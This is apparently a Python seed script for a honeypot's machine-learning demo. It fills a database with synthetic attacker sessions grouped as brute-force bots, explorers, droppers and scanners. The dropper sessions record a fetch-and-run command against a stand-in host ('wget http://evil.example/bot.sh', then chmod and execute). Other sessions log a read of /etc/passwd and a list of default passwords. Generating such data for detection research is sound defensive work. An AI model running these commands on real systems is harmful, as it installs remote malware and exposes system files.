# honeypot/ml/seed_demo.py: fills data/demo.db with synthetic attacker sessions (demo/tests only).
import random
from honeypot.db import init_db, log_event

PATH = "data/demo.db"
random.seed(1)
init_db(PATH)


def session(ip, svc, logins, commands):
    port = random.randint(40000, 60000)
    log_event(PATH, ip, port, svc, "connect")
    for user, pwd in logins:
        log_event(PATH, ip, port, svc, "login", f"{user}:{pwd}")
    for cmd in commands:
        log_event(PATH, ip, port, svc, "command", cmd)
    log_event(PATH, ip, port, svc, "disconnect")


PASSWORDS = ["123456", "password", "admin", "root", "toor", "qwerty", "letmein", "12345"]

for _ in range(8):      # brute-force bots: many logins, no command
    session("203.0.113.10", random.choice(["ssh", "telnet"]),
            [("root", p) for p in random.sample(PASSWORDS, 6)], [])

for _ in range(5):      # human explorers
    session("198.51.100.20", "ssh", [("admin", "admin")],
            ["whoami", "id", "uname -a", "cat /etc/passwd", "ls", "ps aux"])

for _ in range(5):      # malware droppers
    session("192.0.2.30", "telnet", [("root", "root")],
            ["cd /tmp", "wget http://evil.example/bot.sh", "chmod +x bot.sh", "./bot.sh"])

for _ in range(6):      # scanners: connect, no real interaction
    session("203.0.113.40", "telnet", [], [])
    log_event(PATH, "203.0.113.41", 51000, "http", "request", "GET / HTTP/1.0")

print("Base de démo créée :", PATH)
